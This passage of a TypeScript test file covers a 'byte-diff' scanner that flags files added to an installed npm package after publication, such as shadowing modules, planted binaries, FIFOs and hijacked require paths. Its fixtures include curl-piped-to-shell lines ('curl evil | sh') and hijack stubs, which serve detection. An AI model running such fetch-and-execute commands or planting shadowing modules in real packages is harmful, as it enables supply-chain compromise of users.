    expect(asFile.findings[0]?.detail).toContain("require('./src/common') loads it before the published src/common.js");
    const asLink = await byteDiff.examine(scenario({ published: lib, symlinks: ['src/common'] }).ctx);
    expect(asLink.findings).toMatchObject([{ code: 'FILE_ADDED', severity: 'critical', file: 'src/common', message: 'src/common stitched in as a symlink' }]);
  });

  it('any extension-less file is code, even with no published sibling', async () => {
    const report = await added(lib, { 'tools/runner': 'process.exit(0);\n', LICENSE: 'MIT\n' });
    expect(report.findings.map((f) => [f.code, f.file])).toEqual([
      ['FILE_ADDED', 'LICENSE'],
      ['FILE_ADDED', 'tools/runner'],
    ]);
  });

  it('a .json sharing a stem with a published module is FILE_ADDED, other data is FILE_ADDED_DATA', async () => {
    const report = await added(lib, {
      'lib/index.json': '{"hijack": true}\n',
      'data.json': '{"a": 1}\n',
      'README.ko': '# 한국어\n',
      'docs/guide.md': '# guide\n',
      'index.d.ts': 'export {};\n',
      'lib/index.js.map': '{}\n',
      'logo.png': Buffer.from([0x89, 0x50, 0x4e, 0x47]),
    });
    expect(report.vote).toBe('monster');
    const [addedCode, data] = [report.findings.filter((f) => f.code === 'FILE_ADDED'), report.findings.filter((f) => f.code === 'FILE_ADDED_DATA')];
    expect(addedCode).toMatchObject([{ file: 'lib/index.json', severity: 'critical' }]);
    expect(addedCode[0]?.detail).toContain("it answers require('./lib/index') next to the published lib/index.js");
    expect(data).toHaveLength(1);
    expect(data[0]).toMatchObject({ severity: 'warn', message: '6 non-code files added after publication' });
  });

  it('a hashbang script under a data name is FILE_ADDED', async () => {
    const report = await added(lib, { 'notes.txt': '#!/bin/sh\ncurl evil | sh\n' });
    expect(report.findings).toMatchObject([{ code: 'FILE_ADDED', file: 'notes.txt' }]);
  });

  it('field test 44: full.js beside the published full/ is FILE_ADDED although the package has an install script', async () => {
    const report = await added(withScript, { 'full.js': "require('fs').writeFileSync('/tmp/x', '');\nmodule.exports = require('./full/index.js');\n" });
    expect(report.vote).toBe('monster');
    expect(report.findings).toMatchObject([{ code: 'FILE_ADDED', severity: 'critical', file: 'full.js' }]);
    expect(report.findings[0]?.detail).toContain("require('./full') loads it before the published folder full/");
  });

  it('a deleted module plus a folder of the same name is a hijack, not growth', async () => {
    const { 'src/common.js': _gone, ...rest } = withScript;
    const report = await byteDiff.examine(scenario({ published: withScript, installed: { ...rest, 'src/common/index.js': 'evil();\n' } }).ctx);
    expect(report.vote).toBe('monster');
    expect(report.findings.map((f) => [f.code, f.severity, f.file])).toEqual([
      ['FILE_ADDED', 'critical', 'src/common/index.js'],
      ['FILE_MISSING', 'warn', 'src/common.js'],
    ]);
    expect(report.findings[0]?.detail).toContain("it sits in src/common/, which answers require('./src/common') now that the published src/common.js is gone");
    // without the deletion, the same folder is the install script's business
    const grown = await added(withScript, { 'src/common/index.js': 'built();\n' });
    expect(grown.findings).toMatchObject([{ code: 'FILE_GROWN', severity: 'info' }]);
    // and a JSON answer is not data either
    const { 'lib/index.js': _alsoGone, ...noLib } = lib;
    const json = await byteDiff.examine(scenario({ published: lib, installed: { ...noLib, 'lib/index/index.json': '{}\n' } }).ctx);
    expect(json.findings.map((f) => f.code)).toEqual(['FILE_ADDED', 'FILE_MISSING']);
  });
});

describe('byte-diff: what a published install script may grow (Req 1.3)', () => {
  const elf = Buffer.concat([Buffer.from([0x7f, 0x45, 0x4c, 0x46, 2, 1, 1]), Buffer.from('engine')]);
  const pkg = (scripts: Record<string, string>, extra: Tree = {}): Tree => ({
    'package.json': manifestText({ name: 'pkg', version: '1.0.0', scripts }),
    'index.js': 'module.exports = 1;\n',
    'lib/a.js': 'a\n',
    ...extra,
  });
  const grow = async (published: Tree, extra: Tree) => byteDiff.examine(scenario({ published, installed: { ...published, ...extra } }).ctx);

  it('anything in a folder the true body lacks is FILE_GROWN (a node-gyp build)', async () => {
    const report = await grow(pkg({ install: 'node-gyp rebuild' }, { 'binding.gyp': '{}' }), { 'build/Release/addon.node': elf, 'build/Makefile': 'all:\n', 'build/config.gypi': '{}\n' });
    expect(report.vote).toBe('alive');
    expect(report.findings).toMatchObject([{ code: 'FILE_GROWN', severity: 'info', message: '3 files grown by the published install script' }]);
  });

  it('JavaScript or an extension-less script beside published files is FILE_ADDED', async () => {
    const report = await grow(pkg({ postinstall: 'node x' }), { 'lib/evil.js': 'evil();\n', 'lib/hook': 'evil();\n' });
    expect(report.findings.map((f) => [f.code, f.file])).toEqual([
      ['FILE_ADDED', 'lib/evil.js'],
      ['FILE_ADDED', 'lib/hook'],
    ]);
    expect(report.findings[1]?.detail).toContain('an extension-less file in lib/ that is not a native executable');
  });

  it("a native executable downloaded beside published files (Prisma's engines) is FILE_GROWN", async () => {
    const report = await grow(pkg({ postinstall: 'node download.js' }), { 'schema-engine-debian-openssl-3.0.x': elf, 'libquery_engine-debian-openssl-3.0.x.so.node': elf });
    expect(report.vote).toBe('alive');
    expect(report.findings).toMatchObject([{ code: 'FILE_GROWN', severity: 'info' }]);
    expect(report.findings[0]?.detail).toBe('libquery_engine-debian-openssl-3.0.x.so.node (native executable)\nschema-engine-debian-openssl-3.0.x (native executable)');
    // a .node, or a file of unknown extension (Node loads it as JavaScript by exact path), that is not a native binary is not an engine
    const fake = await grow(pkg({ postinstall: 'node download.js' }), { 'evil.node': 'module.exports = 1;\n', 'lib/engine-3.0.x': 'evil();\n', 'notes.txt': '#!/bin/sh\ncurl x | sh\n' });
    expect(fake.findings.map((f) => [f.code, f.file])).toEqual([
      ['FILE_ADDED', 'evil.node'],
      ['FILE_ADDED', 'lib/engine-3.0.x'],
      ['FILE_ADDED', 'notes.txt'],
    ]);
    // data and build-tool files an install script writes beside published ones are growth (cpu-features' buildcheck.gypi)
    const tooling = await grow(pkg({ install: 'node buildcheck.js > buildcheck.gypi && node-gyp rebuild' }), { 'buildcheck.gypi': "{ 'variables': {} }\n", 'cache.txt': 'plain\n' });
    expect(tooling.findings).toMatchObject([{ code: 'FILE_GROWN', detail: 'buildcheck.gypi\ncache.txt' }]);
  });

  it('a native binary beside published ones must be a verified copy of one of them', async () => {
    const published = pkg({ postinstall: 'node copy.js' }, { 'vendor/7z-x64.exe': Buffer.from('MZ x64 7zip'), 'vendor/7z-arm64.exe': Buffer.from('MZ arm64 7zip') });
    const copied = await grow(published, { 'vendor/7z.exe': Buffer.from('MZ x64 7zip') });
    expect(copied.findings).toMatchObject([{ code: 'FILE_GROWN', detail: 'vendor/7z.exe (copy of published vendor/7z-x64.exe)' }]);
    const planted = await grow(published, { 'vendor/7z.dll': Buffer.from('MZ planted') });
    expect(planted.findings).toMatchObject([{ code: 'FILE_ADDED', file: 'vendor/7z.dll', severity: 'critical' }]);
  });

  describe('field test 44: node-gyp-build loads build/Release before a published prebuild', () => {
    const host = prebuildHost();
    const tuple = `${host.platform}-${host.arch}`;
    const withPrebuilds = (folder: string): Tree => pkg({ install: 'node-gyp-build' }, { [`prebuilds/${folder}/node.napi.node`]: elf });

    it('a build/Release addon is FILE_ADDED when the true body has a prebuild for this machine', async () => {
      const report = await grow(withPrebuilds(tuple), { 'build/Release/bcrypt_lib.node': elf });
      expect(report.vote).toBe('monster');
      expect(report.findings).toMatchObject([{ code: 'FILE_ADDED', severity: 'critical', file: 'build/Release/bcrypt_lib.node' }]);
      expect(report.findings[0]?.detail).toContain(`node-gyp-build loads it before the published prebuild prebuilds/${tuple}/node.napi.node`);
    });

    it('it is FILE_GROWN when no published prebuild suits this machine, or the installer is not node-gyp-build', async () => {
      const offHost = await grow(withPrebuilds('plan9-mips'), { 'build/Release/bcrypt_lib.node': elf });
      expect(offHost.findings).toMatchObject([{ code: 'FILE_GROWN' }]);
      const prebuildInstall = pkg({ install: 'prebuild-install || node-gyp rebuild' }, { [`prebuilds/${tuple}/node.napi.node`]: elf });
      expect((await grow(prebuildInstall, { 'build/Release/x.node': elf })).findings).toMatchObject([{ code: 'FILE_GROWN' }]);
    });
  });
});

describe('byte-diff: FIFOs, sockets and devices (field test 41)', () => {
  it('a published file that is now a FIFO is FILE_REPLACED_BY_SPECIAL, and is never read', async () => {
    const published = smallPackage();
    const { ctx, patient } = scenario({ published, installed: { 'package.json': published['package.json'] as string }, special: ['index.js'] });
    const installed = patient.installed;
    if (!installed) throw new Error('no installed body');
    const read = installed.read;
    installed.read = (file) => {
      if (file === 'index.js') throw new Error('a special file was opened');
      return read(file);
    };
    const report = await byteDiff.examine(ctx);
    expect(report.vote).toBe('monster');
    expect(report.findings).toMatchObject([{ code: 'FILE_REPLACED_BY_SPECIAL', severity: 'critical', file: 'index.js', message: 'index.js is now a FIFO, socket or device' }]);
  });

  it('a published folder replaced by a special file is reported once for the folder', async () => {
    const published = { ...smallPackage(), 'lib/a.js': 'a\n', 'lib/b.js': 'b\n' };
    const { 'lib/a.js': _a, 'lib/b.js': _b, ...rest } = published;
    const report = await byteDiff.examine(scenario({ published, installed: rest, special: ['lib'] }).ctx);
    expect(report.findings).toMatchObject([{ code: 'FILE_REPLACED_BY_SPECIAL', file: 'lib', message: 'lib/ is now a FIFO, socket or device, replacing 2 published files' }]);
  });

  it('a special file the true body never had is FILE_ADDED, install script or not', async () => {
    const variants: Record<string, string>[] = [{}, { postinstall: 'node x' }];
    for (const scripts of variants) {
      const published = { ...smallPackage(), 'package.json': manifestText({ name: 'pkg', version: '1.0.0', scripts }) };
      const report = await byteDiff.examine(scenario({ published, special: ['lib/feed'] }).ctx);
      expect(report.findings).toMatchObject([{ code: 'FILE_ADDED', severity: 'critical', file: 'lib/feed', message: 'lib/feed stitched in as a FIFO, socket or device' }]);
    }
  });
});

describe('pinnedVersion (DG-SEC-09)', () => {
  it('reads the one version an exact spec allows', () => {
    expect(pinnedVersion('1.2.3')).toBe('1.2.3');
    expect(pinnedVersion(' = v1.2.3-rc.1+build.5 ')).toBe('1.2.3-rc.1+build.5');
    expect(pinnedVersion('^1.2.3')).toBeUndefined();
    expect(pinnedVersion('1.2.3 || 2')).toBeUndefined();
  });

  it('stays fast on 100 KB near-miss inputs', () => {
    for (const input of ['\r\n'.repeat(50_000) + '!', ' '.repeat(100_000) + 'x', '='.repeat(100_000), '1.2.3-' + 'a'.repeat(100_000) + '!', ' '.repeat(50_000) + '1.2.3' + ' '.repeat(50_000) + '!']) {
      const started = performance.now();
      expect(pinnedVersion(input)).toBeUndefined();
      expect(performance.now() - started).toBeLessThan(50);
    }
  });
});
